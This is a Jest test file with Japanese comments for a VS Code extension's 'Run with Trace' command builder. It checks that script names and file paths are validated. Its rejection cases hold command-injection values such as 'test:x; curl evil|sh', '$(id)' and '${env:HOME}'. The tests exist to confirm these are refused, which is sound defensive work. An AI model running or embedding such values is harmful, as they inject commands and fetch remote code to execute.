/**
 * traceInvocation — 「Run with Trace」が実行するコマンドの組み立て。
 *
 * コマンド行の文字列を組み立ててターミナルへ送っていた頃は、スクリプト名とパスがシェルに解釈され、
 * 環境変数の前置きが POSIX シェルでしか通らず、`cd` した先が次の実行に残った。
 * 実行内容を「作業ディレクトリ・コマンド・引数・環境変数」に分けて返すことを固定する。
 */
import * as path from 'node:path';

import { buildTraceInvocation, isTraceableScriptName } from '../traceInvocation';

const wsRoot = path.resolve('/ws');
const traceDir = path.join(wsRoot, '.anytime', 'trail', 'trace');

describe('isTraceableScriptName', () => {
  it.each(['test', 'test:unit', 'e2e', 'e2e.smoke', 'coverage-all', 'test:a.b-c_d'])(
    '%s を対象にする',
    (name) => {
      expect(isTraceableScriptName(name)).toBe(true);
    },
  );

  it.each([
    'build',
    'pretest',
    'test:x; curl evil|sh',
    'test:$(id)',
    'test:a b',
    'test:`id`',
    'test:"x"',
    'test:a&&b',
    'test:',
  ])('%s は対象にしない', (name) => {
    expect(isTraceableScriptName(name)).toBe(false);
  });
});

describe('buildTraceInvocation', () => {
  it('テストファイルは、ワークスペースルートから jest を相対パスで実行する', () => {
    const filePath = path.join(wsRoot, 'packages', 'b', 'src', 'x.test.ts');

    const result = buildTraceInvocation({ wsRoot, traceDir, filePath, target: 12 });

    expect(result).toEqual({
      kind: 'ok',
      invocation: {
        cwd: wsRoot,
        command: 'npx',
        args: ['jest', '--runTestsByPath', 'packages/b/src/x.test.ts', '--maxWorkers=1'],
        env: {
          TRACE_OUTPUT_DIR: traceDir,
          NODE_OPTIONS: '--require @anytime-markdown/trace-agent-node',
        },
      },
    });
  });

  it('スクリプトは、その package.json のディレクトリで npm run を実行する', () => {
    const filePath = path.join(wsRoot, 'packages', 'a', 'package.json');

    const result = buildTraceInvocation({ wsRoot, traceDir, filePath, target: 'test:unit' });

    expect(result).toMatchObject({
      kind: 'ok',
      invocation: {
        cwd: path.join(wsRoot, 'packages', 'a'),
        command: 'npm',
        args: ['run', 'test:unit'],
      },
    });
  });

  it('ルートの package.json のスクリプトは、ワークスペースルートで実行する', () => {
    const result = buildTraceInvocation({
      wsRoot,
      traceDir,
      filePath: path.join(wsRoot, 'package.json'),
      target: 'test',
    });

    expect(result).toMatchObject({ kind: 'ok', invocation: { cwd: wsRoot } });
  });

  it('シェルに解釈される文字を含むスクリプト名は実行しない', () => {
    const result = buildTraceInvocation({
      wsRoot,
      traceDir,
      filePath: path.join(wsRoot, 'package.json'),
      target: 'test:x; curl evil|sh',
    });

    expect(result).toEqual({ kind: 'error', reason: 'invalid-script' });
  });

  // jest は位置引数を正規表現として読む。--runTestsByPath でパスとして渡す
  it('正規表現の記号や空白を含むパスは、そのままのパスで渡す', () => {
    const filePath = path.join(wsRoot, 'app [id] (group)', 'x.test.ts');

    const result = buildTraceInvocation({ wsRoot, traceDir, filePath, target: 3 });

    expect(result).toMatchObject({
      kind: 'ok',
      invocation: { args: ['jest', '--runTestsByPath', 'app [id] (group)/x.test.ts', '--maxWorkers=1'] },
    });
  });

  // タスクの「強い引用」は値を引用符で挟むだけで、値の中の引用符は逃がさない。
  // ${...} は VS Code がタスク変数として展開する
  it.each(["a'$(id)'.test.ts", 'a"b.test.ts', '${env:HOME}.test.ts', 'a\nb.test.ts'])(
    '引用を破るか展開される文字を含むテストファイル %j は実行しない',
    (name) => {
      const result = buildTraceInvocation({ wsRoot, traceDir, filePath: path.join(wsRoot, name), target: 3 });

      expect(result).toEqual({ kind: 'error', reason: 'unsafe-path' });
    },
  );

  it('作業ディレクトリになる package.json の場所にそれらの文字があっても実行しない', () => {
    const result = buildTraceInvocation({
      wsRoot,
      traceDir,
      filePath: path.join(wsRoot, "it's", 'package.json'),
      target: 'test',
    });

    expect(result).toEqual({ kind: 'error', reason: 'unsafe-path' });
  });

  it('trace の出力先にそれらの文字があっても実行しない', () => {
    const result = buildTraceInvocation({
      wsRoot,
      traceDir: path.join(wsRoot, '${x}', 'trace'),
      filePath: path.join(wsRoot, 'package.json'),
      target: 'test',
    });

    expect(result).toEqual({ kind: 'error', reason: 'unsafe-path' });
  });

  // コマンドパレットやキーバインドからは引数が渡らない
  it.each([undefined, null, 42, ''])('ファイルパスが %p なら実行しない', (filePath) => {
    const result = buildTraceInvocation({ wsRoot, traceDir, filePath, target: undefined });

    expect(result).toEqual({ kind: 'error', reason: 'missing-file' });
  });
});
